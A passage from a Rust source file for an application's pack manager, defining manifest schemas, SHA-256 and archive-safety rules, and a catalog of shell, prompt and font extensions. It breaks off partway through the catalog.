//! Declarative optional Pack Manager for byndery.
//!
//! Manages curated official extensions (MSYS2 + zsh, Powerlevel10k + zsh plugins,
//! Clink, Starship, Nerd Fonts, CLI essentials, declarative niche language
//! grammars, and per-language LSP definitions) alongside user-registered
//! third-party manifests (`<data>/custom-packs.json`).
//!
//! Security guarantees:
//! - Strictly declarative manifests: no arbitrary shell commands; only
//!   allowlisted `postInstallSteps` (`msys2_configure`, `clink_configure`,
//!   `materialize_language_pack`).
//! - Mandatory SHA-256 verification before extraction (via manifest digest or
//!   official GitHub `.sha256` sidecar), failing closed if unavailable.
//! - Strict zip-slip / path traversal and unsafe symlink rejection for all
//!   archive formats (`tar.zst`, `tar.gz`, `zip`, `raw`).
//! - Staged extraction with atomic swap (or overlay repair preserving user
//!   additions such as extra MSYS2 pacman packages).

use crate::paths::{normalize_path, Dirs};
use crate::updater;
use futures_util::StreamExt;
use regex::Regex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

const BYNDERY_REPO: &str = "thd2020/byndery";
const PACKS_RELEASE_TAG: &str = "packs-v1";
const RECEIPT_FILE: &str = "pack.installed.json";
const LSP_CONFIG_FILE: &str = "lsp-config.json";
const MSYS_BASE_STAMP: &str = ".byndery-base";
const MAX_CUSTOM_MANIFEST_BYTES: usize = 1024 * 1024; // 1 MiB
const MAX_GRAMMAR_FILE_BYTES: u64 = 1024 * 1024; // 1 MiB
const MAX_SIDECAR_BYTES: usize = 4 * 1024; // 4 KiB
const MAX_EXTRACT_BYTES: u64 = 1024 * 1024 * 1024; // 1 GiB uncompressed total
const MAX_EXTRACT_ENTRIES: u64 = 50_000;

const VALID_PLATFORMS: &[&str] = &[
    "windows-x64",
    "windows-arm64",
    "macos-x64",
    "macos-arm64",
    "linux-x64",
    "linux-arm64",
    "any",
];

const ALLOWED_POST_INSTALL_STEPS: &[&str] = &[
    "msys2_configure",
    "clink_configure",
    "materialize_language_pack",
];

// ---------------------------------------------------------------------------
// Public Serde schema (1:1 camelCase mirror of src/shared/packs.ts)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum PackKind {
    ShellEnv,
    Prompt,
    Font,
    CliTools,
    Language,
    #[serde(rename = "office-editor")]
    OfficeEditor,
    ThemeBundle,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PackArchiveFormat {
    #[serde(rename = "tar.zst")]
    TarZst,
    #[serde(rename = "tar.gz")]
    TarGz,
    #[serde(rename = "zip")]
    Zip,
    #[serde(rename = "raw")]
    Raw,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackArtifact {
    pub filename: String,
    pub urls: BTreeMap<String, String>,
    #[serde(default)]
    pub sha256: String,
    #[serde(default)]
    pub size: u64,
    pub format: PackArchiveFormat,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub target_subdir: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackFontSpec {
    pub family: String,
    pub file: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub weight: Option<u16>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub style: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackGrammarSpec {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub extensions: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub filenames: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub aliases: Option<Vec<String>>,
    pub grammar_file: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackLspSpec {
    pub id: String,
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub language_ids: Vec<String>,
    #[serde(default)]
    pub extensions: Vec<String>,
    #[serde(default)]
    pub root_markers: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub install_command: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub homepage: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackLinterSpec {
    pub id: String,
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub extensions: Vec<String>,
    #[serde(default)]
    pub language_ids: Vec<String>,
    pub format: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub stdin: Option<bool>,
}

/// Declarative syntax grammar definition (1:1 camelCase mirror of
/// `DeclarativeGrammar` in `src/shared/api.ts`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DeclarativeGrammar {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub extensions: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub filenames: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub aliases: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub line_comment: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub block_comment: Option<[String; 2]>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub keywords: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub types: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub builtins: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub constants: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub operators: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub string_delimiters: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub number_pattern: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub case_insensitive: Option<bool>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackEditorEngineSpec {
    pub id: String,
    pub name: String,
    pub family: String,
    #[serde(default)]
    pub extensions: Vec<String>,
    pub entry_html: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub license_notice: Option<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackProvides {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub profiles: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bins: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fonts: Option<Vec<PackFontSpec>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub prompt: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub zsh_plugins: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub grammars: Option<Vec<PackGrammarSpec>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lsp: Option<Vec<PackLspSpec>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub linters: Option<Vec<PackLinterSpec>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub editor_engine: Option<PackEditorEngineSpec>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackPlatformSpec {
    pub artifacts: Vec<PackArtifact>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub post_install_steps: Option<Vec<String>>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackUsageTip {
    pub title: String,
    pub detail: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub shortcut: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub settings_section: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackRelatedSetting {
    pub label: String,
    pub section: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub query: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackManifest {
    pub id: String,
    pub name: String,
    pub version: String,
    pub kind: PackKind,
    #[serde(default)]
    pub summary: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub license: String,
    #[serde(default)]
    pub homepage: String,
    #[serde(default)]
    pub official: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub publisher: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub highlights: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub usage_tips: Option<Vec<PackUsageTip>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub related_settings: Option<Vec<PackRelatedSetting>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runtime_mode: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tags: Option<Vec<String>>,
    pub platforms: BTreeMap<String, PackPlatformSpec>,
    #[serde(default)]
    pub provides: PackProvides,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub health_check: Option<Vec<String>>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackInstalledItem {
    pub kind: String,
    pub label: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub detail: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub active: Option<bool>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackStatus {
    pub manifest: PackManifest,
    pub supported: bool,
    pub installed: bool,
    pub installed_version: Option<String>,
    pub update_available: bool,
    pub healthy: bool,
    pub missing: Vec<String>,
    pub install_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_at: Option<i64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_size_bytes: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub download_size_bytes: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_items: Option<Vec<PackInstalledItem>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub extra_packages: Option<Vec<String>>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum PackStage {
    Downloading,
    Verifying,
    Extracting,
    Configuring,
    Done,
    Error,
    Cancelled,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PackProgressEvent {
    pub pack_id: String,
    pub stage: PackStage,
    pub fraction: f64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bytes_downloaded: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bytes_total: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub message: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct MirrorProbeResult {
    pub preset: String,
    pub latency_ms: Option<u64>,
    pub recommended: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct InstalledReceipt {
    pub id: String,
    pub version: String,
    pub installed_at: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_at_ms: Option<i64>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub linked_bins: Vec<String>,
}

// ---------------------------------------------------------------------------
// Platform detection & official built-in catalog
// ---------------------------------------------------------------------------

pub fn current_platform_key() -> &'static str {
    match (std::env::consts::OS, std::env::consts::ARCH) {
        ("windows", "aarch64") => "windows-arm64",
        ("windows", _) => "windows-x64",
        ("macos", "aarch64") => "macos-arm64",
        ("macos", _) => "macos-x64",
        ("linux", "aarch64") => "linux-arm64",
        _ => "linux-x64",
    }
}

pub fn resolve_platform_spec<'a>(manifest: &'a PackManifest, platform: &str) -> Option<&'a PackPlatformSpec> {
    manifest.platforms.get(platform).or_else(|| manifest.platforms.get("any"))
}

fn gh_mirrors(global_url: &str) -> BTreeMap<String, String> {
    let mut urls = BTreeMap::new();
    urls.insert("global".into(), global_url.to_string());
    urls.insert("china".into(), format!("https://ghfast.top/{global_url}"));
    urls
}

struct GhArtifactSpec<'a> {
    repo: &'a str,
    tag: &'a str,
    asset: &'a str,
    filename: &'a str,
    sha256: &'a str,
    size: u64,
    format: PackArchiveFormat,
    target_subdir: Option<&'a str>,
}

fn gh_release_artifact(spec: GhArtifactSpec<'_>) -> PackArtifact {
    let url = format!(
        "https://github.com/{}/releases/download/{}/{}",
        spec.repo, spec.tag, spec.asset
    );
    PackArtifact {
        filename: spec.filename.to_string(),
        urls: gh_mirrors(&url),
        sha256: spec.sha256.to_string(),
        size: spec.size,
        format: spec.format,
        target_subdir: spec.target_subdir.map(String::from),
    }
}

fn offline_language_platforms() -> BTreeMap<String, PackPlatformSpec> {
    BTreeMap::from([(
        "any".into(),
        PackPlatformSpec {
            artifacts: Vec::new(),
            post_install_steps: Some(vec!["materialize_language_pack".into()]),
        },
    )])
}

/// Curated built-in official extension catalog (19 extensions: 8 shell/prompt/font/CLI + 7 language + 4 office editors).
pub fn official_catalog() -> Vec<PackManifest> {
    vec![
        // 1. msys2-zsh
        PackManifest {
            id: "msys2-zsh".into(),
            name: "MSYS2 + Zsh + Git".into(),
            version: "2026.09.27".into(),
            kind: PackKind::ShellEnv,
            summary: "MSYS2 UCRT64 shell environment with zsh, git, and pacman on Windows.".into(),
            description: "Installs an isolated MSYS2 UCRT64 tree with zsh, git, zstd, and pacman in Byndery's local data folder. Uses your configured pacman mirror and preserves user-installed pacman packages on repair.".into(),
            license: "GPL-3.0-or-later / MIT / BSD".into(),
            homepage: "https://www.msys2.org/".into(),
            official: true,
            publisher: Some("Byndery · MSYS2".into()),
            highlights: Some(sv(&[
                "Isolated MSYS2 UCRT64 environment installed inside Byndery's local data directory",
                "Ships zsh, git, zstd, and pacman ready to use without system-wide PATH changes",
                "Inherits your Windows PATH so node, cargo, python, and native tools work seamlessly",
                "Overlay repair restores base files while keeping user-installed pacman packages",
            ])),
            usage_tips: Some(vec![
                tip("Open a Zsh terminal", "Select zsh (MSYS2 Pack) from the profile menu or make it your default profile.", Some("Ctrl+T"), Some("terminal-defaults")),
                tip("Install extra Unix tools", "Run `pacman -S <pkg>` inside Zsh; choose a fast mirror in Integrations & Mirrors.", None, Some("integrations-mirrors")),
            ]),
            related_settings: Some(vec![
                rel_setting("Terminal Profiles", "terminal-defaults", None),
                rel_setting("Mirrors & Downloads", "integrations-mirrors", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Windows", "Zsh", "Git", "Pacman"])),
            platforms: BTreeMap::from([(
                "windows-x64".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-msys2-zsh-2026.09.27-windows-x64.tar.zst",
                        filename: "byndery-msys2-zsh-2026.09.27-windows-x64.tar.zst",
                        sha256: "",
                        size: 45_000_000,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: Some(vec!["msys2_configure".into()]),
                },
            )]),
            provides: PackProvides {
                profiles: Some(vec!["zsh".into()]),
                ..Default::default()
            },
            health_check: Some(vec![
                "usr/bin/msys-2.0.dll".into(),
                "usr/bin/zsh.exe".into(),
                "usr/bin/bash.exe".into(),
                "usr/bin/git.exe".into(),
                "usr/bin/pacman.exe".into(),
                "etc/fstab".into(),
                "etc/nsswitch.conf".into(),
            ]),
        },
        // 2. zsh-powerlevel10k
        PackManifest {
            id: "zsh-powerlevel10k".into(),
            name: "Powerlevel10k + Zsh Plugins".into(),
            version: "1.0.0".into(),
            kind: PackKind::Prompt,
            summary: "Powerlevel10k prompt theme, gitstatusd, and Zsh plugins.".into(),
            description: "Installs Powerlevel10k with gitstatusd, zsh-autosuggestions, zsh-syntax-highlighting, zsh-completions, zsh-history-substring-search, and git aliases.".into(),
            license: "MIT / BSD-3-Clause".into(),
            homepage: "https://github.com/romkatv/powerlevel10k".into(),
            official: true,
            publisher: Some("Byndery · Powerlevel10k".into()),
            highlights: Some(sv(&[
                "Instant Powerlevel10k prompt powered by native gitstatusd for fast Git indicators",
                "Includes zsh-autosuggestions and zsh-syntax-highlighting out of the box",
                "Adds zsh-completions and history-substring-search for quicker command recall",
                "Automatically defers to your own ~/.p10k.zsh or promptStyle profile setting",
            ])),
            usage_tips: Some(vec![
                tip("Choose Rainbow or Lean style", "Switch prompt style per profile in Terminal Shell settings.", None, Some("terminal-shell")),
                tip("Pair with a Nerd Font", "Install Symbols Nerd Font Mono or JetBrains Mono NF so Git and folder icons render cleanly.", None, Some("terminal-defaults")),
            ]),
            related_settings: Some(vec![
                rel_setting("Shell & Prompt Style", "terminal-shell", None),
                rel_setting("Terminal Font", "terminal-defaults", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Zsh", "Prompt", "Git Status", "Plugins"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: BYNDERY_REPO,
                        tag: PACKS_RELEASE_TAG,
                        asset: "byndery-zsh-powerlevel10k-1.0.0-any.tar.zst",
                        filename: "byndery-zsh-powerlevel10k-1.0.0-any.tar.zst",
                        sha256: "",
                        size: 4_500_000,
                        format: PackArchiveFormat::TarZst,
                        target_subdir: None,
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                prompt: Some("p10k".into()),
                zsh_plugins: Some(true),
                ..Default::default()
            },
            health_check: Some(vec![
                "powerlevel10k/powerlevel10k.zsh-theme".into(),
                "zsh-plugins/zsh-autosuggestions/zsh-autosuggestions.zsh".into(),
                "zsh-plugins/zsh-syntax-highlighting/zsh-syntax-highlighting.zsh".into(),
            ]),
        },
        // 3. clink
        PackManifest {
            id: "clink".into(),
            name: "Clink for Command Prompt".into(),
            version: "1.9.37".into(),
            kind: PackKind::ShellEnv,
            summary: "GNU Readline editing, history search, completions, and OSC 133/7 hooks for cmd.exe.".into(),
            description: "Adds Readline line editing, persistent history, tab completion, and OSC 133/7 prompt markers to Windows Command Prompt for command history and folder sync.".into(),
            license: "GPL-3.0-only".into(),
            homepage: "https://chrisant996.github.io/clink/".into(),
            official: true,
            publisher: Some("Byndery · Clink".into()),
            highlights: Some(sv(&[
                "GNU Readline keybindings, reverse search, and persistent history inside cmd.exe",
                "Emits OSC 133, OSC 633;E, and OSC 7 hooks for Command History and explorer sync",
                "Context-aware tab completion and autosuggestions for Windows commands",
                "Automatically loads Starship prompt in cmd.exe when the Starship extension is installed",
            ])),
            usage_tips: Some(vec![
                tip("Launch enhanced Command Prompt", "Open a new Command Prompt tab—Clink injects automatically without modifying Windows Registry.", Some("Ctrl+T"), Some("terminal-defaults")),
                tip("Inspect captured CMD runs", "Every command and exit code appears in Byndery's Command History sidebar.", None, Some("terminal-history")),
            ]),
            related_settings: Some(vec![
                rel_setting("Command History", "terminal-history", None),
                rel_setting("Terminal Profiles", "terminal-defaults", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Windows", "CMD", "Readline", "OSC 133"])),
            platforms: {
                let spec = PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: "chrisant996/clink",
                        tag: "v1.9.37",
                        asset: "clink.1.9.37.7ac257.zip",
                        filename: "clink.1.9.37.7ac257.zip",
                        sha256: "89cb2deccad968e5569eb039baca51a27add52d90e71a37d4f60de19265380d5",
                        size: 3_986_481,
                        format: PackArchiveFormat::Zip,
                        target_subdir: None,
                    })],
                    post_install_steps: Some(vec!["clink_configure".into()]),
                };
                BTreeMap::from([("windows-x64".into(), spec.clone()), ("windows-arm64".into(), spec)])
            },
            provides: PackProvides {
                profiles: Some(vec!["cmd".into()]),
                ..Default::default()
            },
            health_check: Some(vec!["clink.bat".into(), "scripts/byndery_osc.lua".into()]),
        },
        // 4. starship
        PackManifest {
            id: "starship".into(),
            name: "Starship Prompt".into(),
            version: "1.27.0".into(),
            kind: PackKind::Prompt,
            summary: "Cross-shell prompt written in Rust for PowerShell, zsh, bash, fish, and cmd with Clink.".into(),
            description: "Displays git status, active toolchains, command duration, and exit codes across shells.".into(),
            license: "ISC".into(),
            homepage: "https://starship.rs/".into(),
            official: true,
            publisher: Some("Byndery · Starship".into()),
            highlights: Some(sv(&[
                "Consistent, fast Rust prompt across PowerShell, Zsh, Bash, and Command Prompt + Clink",
                "Shows Git branch/status, active language runtimes, execution duration, and exit codes",
                "Installed locally in Byndery without modifying global shell rc files",
                "Automatically honors your ~/.config/starship.toml customization",
            ])),
            usage_tips: Some(vec![
                tip("Activate on any shell profile", "New tabs pick up Starship automatically in Auto prompt mode, or force it per profile.", None, Some("terminal-shell")),
                tip("Customize prompt segments", "Edit `~/.config/starship.toml` to tune Git, Node, Rust, or Python modules.", None, None),
            ]),
            related_settings: Some(vec![
                rel_setting("Shell & Prompt Style", "terminal-shell", None),
                rel_setting("Terminal Profiles", "terminal-defaults", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Prompt", "Cross-Shell", "Git", "Rust"])),
            platforms: BTreeMap::from([
                (
                    "windows-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-x86_64-pc-windows-msvc.zip",
                            filename: "starship-x86_64-pc-windows-msvc.zip",
                            sha256: "7764f861805376af2812dd78c84fadc16b714cf3f346baed9b597bfda8484403",
                            size: 4_818_893,
                            format: PackArchiveFormat::Zip,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
                (
                    "windows-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-aarch64-pc-windows-msvc.zip",
                            filename: "starship-aarch64-pc-windows-msvc.zip",
                            sha256: "1822b6cf1af28071b056976d3f445359d61df324918ffe76c6d0f851eef9366f",
                            size: 4_449_874,
                            format: PackArchiveFormat::Zip,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
                (
                    "macos-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-x86_64-apple-darwin.tar.gz",
                            filename: "starship-x86_64-apple-darwin.tar.gz",
                            sha256: "344e4d38787e0aa86dd522ae5462e6fb6da1227691f81a79ffed480a4563ccb3",
                            size: 4_393_052,
                            format: PackArchiveFormat::TarGz,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
                (
                    "macos-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-aarch64-apple-darwin.tar.gz",
                            filename: "starship-aarch64-apple-darwin.tar.gz",
                            sha256: "5362da8cb2928f98f3ce0ffda697cf0f8de70081db000dae316d6d3a404f6cf0",
                            size: 4_039_405,
                            format: PackArchiveFormat::TarGz,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
                (
                    "linux-x64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-x86_64-unknown-linux-musl.tar.gz",
                            filename: "starship-x86_64-unknown-linux-musl.tar.gz",
                            sha256: "10c8eb4cb3b761d9bf59ea828444c2dab36c900b7d69a69e08814b286969df89",
                            size: 5_215_016,
                            format: PackArchiveFormat::TarGz,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
                (
                    "linux-arm64".into(),
                    PackPlatformSpec {
                        artifacts: vec![gh_release_artifact(GhArtifactSpec {
                            repo: "starship/starship",
                            tag: "v1.27.0",
                            asset: "starship-aarch64-unknown-linux-musl.tar.gz",
                            filename: "starship-aarch64-unknown-linux-musl.tar.gz",
                            sha256: "341f5cbf24699fa0b27ec88965ad25f862ea09e15d35a543fd6ffdff1d2aa00d",
                            size: 4_776_202,
                            format: PackArchiveFormat::TarGz,
                            target_subdir: None,
                        })],
                        post_install_steps: None,
                    },
                ),
            ]),
            provides: PackProvides {
                bins: Some(vec!["starship".into()]),
                prompt: Some("starship".into()),
                ..Default::default()
            },
            health_check: Some(vec!["starship".into()]),
        },
        // 5. nerd-symbols
        PackManifest {
            id: "nerd-symbols".into(),
            name: "Symbols Nerd Font Mono".into(),
            version: "3.5.1".into(),
            kind: PackKind::Font,
            summary: "Symbol fallback font (~3 MB) adding Nerd Font glyphs to any monospace font.".into(),
            description: "Provides Symbols Nerd Font Mono so prompt icons and file glyphs display alongside your existing terminal font without changing your primary typeface.".into(),
            license: "MIT".into(),
            homepage: "https://www.nerdfonts.com/".into(),
            official: true,
            publisher: Some("Byndery · Nerd Fonts".into()),
            highlights: Some(sv(&[
                "Lightweight ~3 MB symbol-only fallback font covering Powerline, Devicons, and Git glyphs",
                "Works with Consolas, Cascadia Mono, SF Mono, or any system monospace font",
                "Dynamically registered in Byndery without needing OS-level font installation",
            ])),
            usage_tips: Some(vec![
                tip("Keep your primary font", "Symbols Nerd Font Mono slots into the fallback chain so prompt icons render immediately.", None, Some("terminal-defaults")),
                tip("Verify icon rendering", "Open a terminal with Starship or Powerlevel10k to see branch and folder glyphs.", None, Some("terminal-shell")),
            ]),
            related_settings: Some(vec![
                rel_setting("Terminal Font", "terminal-defaults", Some("font")),
                rel_setting("Editor Font", "editor-font", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Font", "Icons", "Fallback", "Lightweight"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: "ryanoasis/nerd-fonts",
                        tag: "v3.5.1",
                        asset: "NerdFontsSymbolsOnly.zip",
                        filename: "NerdFontsSymbolsOnly.zip",
                        sha256: "fdca3682534f6f65e1ccb2345b0362ccf67d9b8eca7c8025330946e93e2473bc",
                        size: 3_055_824,
                        format: PackArchiveFormat::Zip,
                        target_subdir: Some("fonts"),
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                fonts: Some(vec![PackFontSpec {
                    family: "Symbols Nerd Font Mono".into(),
                    file: "fonts/SymbolsNerdFontMono-Regular.ttf".into(),
                    weight: Some(400),
                    style: Some("normal".into()),
                }]),
                ..Default::default()
            },
            health_check: Some(vec!["fonts/SymbolsNerdFontMono-Regular.ttf".into()]),
        },
        // 6. jetbrains-mono-nf
        PackManifest {
            id: "jetbrains-mono-nf".into(),
            name: "JetBrains Mono Nerd Font".into(),
            version: "3.5.1".into(),
            kind: PackKind::Font,
            summary: "Monospace font with code ligatures and Nerd Font symbols.".into(),
            description: "Installs JetBrains Mono Nerd Font Mono (Regular, Bold, Italic, Bold Italic) into Byndery's local packs folder.".into(),
            license: "OFL-1.1".into(),
            homepage: "https://www.jetbrains.com/lp/mono/".into(),
            official: true,
            publisher: Some("Byndery · JetBrains".into()),
            highlights: Some(sv(&[
                "Complete Regular, Bold, Italic, and Bold Italic font faces",
                "High x-height letterforms and programming ligatures tuned for long coding sessions",
                "Patched with full Nerd Font icons for prompts, status bars, and TUI tools",
                "Loaded locally in Byndery with no admin privileges required",
            ])),
            usage_tips: Some(vec![
                tip("Activate in Terminal & Editor", "Pick `JetBrainsMono Nerd Font Mono` in Terminal Defaults or Editor Font settings.", None, Some("terminal-defaults")),
                tip("Enable ligatures", "Turn on Font Ligatures in profile defaults for crisp `=>`, `!==`, and `->` glyphs.", None, Some("editor-font")),
            ]),
            related_settings: Some(vec![
                rel_setting("Terminal Font", "terminal-defaults", Some("font")),
                rel_setting("Editor Font", "editor-font", None),
            ]),
            runtime_mode: Some("bundled".into()),
            tags: Some(sv(&["Font", "Ligatures", "Nerd Font", "Monospace"])),
            platforms: BTreeMap::from([(
                "any".into(),
                PackPlatformSpec {
                    artifacts: vec![gh_release_artifact(GhArtifactSpec {
                        repo: "ryanoasis/nerd-fonts",
                        tag: "v3.5.1",
                        asset: "JetBrainsMono.zip",
                        filename: "JetBrainsMono.zip",
                        sha256: "fab782a66f7d3019da64f6572db9fc5d3a4bcb19f9fa13e2d8a62e3693d6396e",
                        size: 133_975_870,
                        format: PackArchiveFormat::Zip,
                        target_subdir: Some("fonts"),
                    })],
                    post_install_steps: None,
                },
            )]),
            provides: PackProvides {
                fonts: Some(vec![
                    PackFontSpec {
                        family: "JetBrainsMono Nerd Font Mono".into(),
